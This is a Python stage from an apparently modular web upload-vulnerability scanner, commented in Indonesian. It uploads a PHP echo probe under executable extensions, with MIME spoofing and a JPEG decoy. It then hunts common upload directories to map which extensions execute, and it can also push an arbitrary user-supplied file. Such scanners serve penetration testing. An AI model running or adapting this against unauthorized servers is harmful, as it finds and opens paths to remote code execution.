# stages/s7_payload.py
import os
import re
import time
import hashlib
import random
from urllib.parse import urlparse
from core.stage import BaseStage
from core.context import ScanContext
from core.http import record_status, polite_delay, stage_budget_ok
from stages.s6_control import locate_stored_file, jpeg_bytes

def locate_probe_url(ctx: ScanContext, res, final_filename: str, action_url: str):
    base = str(ctx.target.base_url).rstrip("/")
    candidates = []

    for c in re.findall(r"""["']?([\w\-/\.%]*""" + re.escape(final_filename) + r""")["']?""", res.text):
        if c not in candidates:
            candidates.append(c)

    parsed_action = urlparse(action_url)
    action_dir = "/".join(parsed_action.path.split("/")[:-1]) + "/"
    dirs = [
        action_dir, "/uploads/", "/files/", "/doc/",
        "/media/", "/images/", "/assets/", "/gallery/", "/uploads/gallery/"
    ]
    for d in dirs:
        cand = base + d + final_filename
        if cand not in candidates:
            candidates.append(cand)

    for cand in candidates:
        test_url = cand if cand.startswith("http") else base + "/" + cand.lstrip("/")
        try:
            vr = ctx.client.get(test_url)
            if vr.status_code == 200 and ("1337" in vr.text or "<?php" in vr.text):
                return test_url
        except Exception:
            continue
    return None

PROBE = b"<?php echo 7*191; ?>"
EXEC_MAP_EXTS = [".php", ".php5", ".phtml", ".php2", ".php7", ".phar", ".inc", ".shtml"]

class S7Payload(BaseStage):
    @property
    def name(self) -> str:
        return "Tahap 7 - Payload PHP"

    def can_run(self, ctx: ScanContext) -> bool:
        return not ctx.aborted and ctx.verdict == "GO"

    def run(self, ctx: ScanContext) -> None:
        print(f"  [{self.name}] Mengirim payload dan memetakan eksekusi...")

        form = ctx.active_form
        action_url = form["action_url"]
        field_name = form["file_fields"][0]
        data_fields = form.get("data_fields", {})
        ajax_headers = {"X-Requested-With": "XMLHttpRequest"}

        sent_md5 = hashlib.md5(PROBE).hexdigest()

        # 1. File kustom user (kalau ada)
        if ctx.local_file_path and os.path.exists(ctx.local_file_path):
            user_filename = os.path.basename(ctx.local_file_path)
            with open(ctx.local_file_path, "rb") as f:
                user_content = f.read()

            mime_user = "image/jpeg" if ctx.gates.get("G-MIME") else "application/octet-stream"
            print(f"      -> Mengunggah file kustom: {user_filename} ({mime_user})")
            if form.get("array_field") or field_name.endswith("[]"):
                files_user = [(field_name, (user_filename, user_content, mime_user))]
            else:
                files_user = {field_name: (user_filename, user_content, mime_user)}

            try:
                polite_delay(0.3, 1.0)
                res_user = ctx.client.post(action_url, files=files_user, data=data_fields, headers=ajax_headers)
                record_status(ctx, res_user.status_code)
                ctx.attempts.append({
                    "kind": "user",
                    "filename": user_filename,
                    "posted_to": action_url,
                    "url": "Lokasi file user tidak terverifikasi",
                    "marker": "NONE",
                    "status": res_user.status_code,
                })
            except Exception as e:
                print(f"         [!] Error upload file user: {e}")

        # 2. P5-14: exec_map per ekstensi dengan probe 7*191
        exec_map = {}
        first_stored_attempt = None
        exec_attempt = None
        mime_probe = "image/jpeg" if ctx.gates.get("G-MIME") else "application/octet-stream"
        req_count = 0

        for ext in EXEC_MAP_EXTS:
            req_count += 1
            if not stage_budget_ok(ctx, 7, req_count):
                print("      [!] Budget request Tahap 7 habis atau diblokir. Berhenti.")
                break
            final_filename = f"probe{ext}"
            polite_delay(0.5, 1.2)

            if form.get("array_field") or field_name.endswith("[]"):
                files = [
                    (field_name, ("safe.jpg", jpeg_bytes(), "image/jpeg")),
                    (field_name, (final_filename, PROBE, mime_probe)),
                ]
            else:
                files = {field_name: (final_filename, PROBE, mime_probe)}
            print(f"      -> Probe {final_filename} ({mime_probe})")

            try:
                res = ctx.client.post(action_url, files=files, data=data_fields, headers=ajax_headers)
                record_status(ctx, res.status_code)

                stored_url = locate_probe_url(ctx, res, final_filename, action_url)

                if not stored_url:
                    exec_map[ext] = "404"
                    continue

                vr = ctx.client.get(stored_url)
                body = vr.text
                ct = (vr.headers.get("content-type") or "").lower()

                if vr.status_code == 404:
                    exec_map[ext] = "404"
                elif "1337" in body and "<?php" not in body:
                    exec_map[ext] = "EXEC"
                else:
                    exec_map[ext] = "SOURCE"

                print(f"         {ext:8s} -> {exec_map[ext]} (ct={ct}, url={stored_url})")

                attempt = {
                    "kind": "probe",
                    "filename": final_filename,
                    "url": stored_url,
                    "marker": "1337",
                    "status": res.status_code,
                    "sent_md5": sent_md5,
                    "initial_executed": exec_map[ext] == "EXEC",
                }

                if first_stored_attempt is None:
                    first_stored_attempt = attempt
                if exec_map[ext] == "EXEC" and exec_attempt is None:
                    exec_attempt = attempt

            except Exception as e:
                print(f"         [!] Error probe {ext}: {e}")
                exec_map[ext] = "404"

        ctx.phpinfo["exec_map"] = exec_map

        print("      -> Peta eksekusi ekstensi:")
        for ext, status in exec_map.items():
            print(f"         {ext:8s} : {status}")

        if exec_attempt:
            ctx.attempts.append(exec_attempt)
        elif first_stored_attempt:
            ctx.attempts.append(first_stored_attempt)
        else:
            print("      [!] Tidak ada probe yang tersimpan di server.")
            ctx.verdict = "UPLOAD_OK_NO_EXEC"
            ctx.evidence.append("Probe 7*191 tidak tersimpan di semua ekstensi")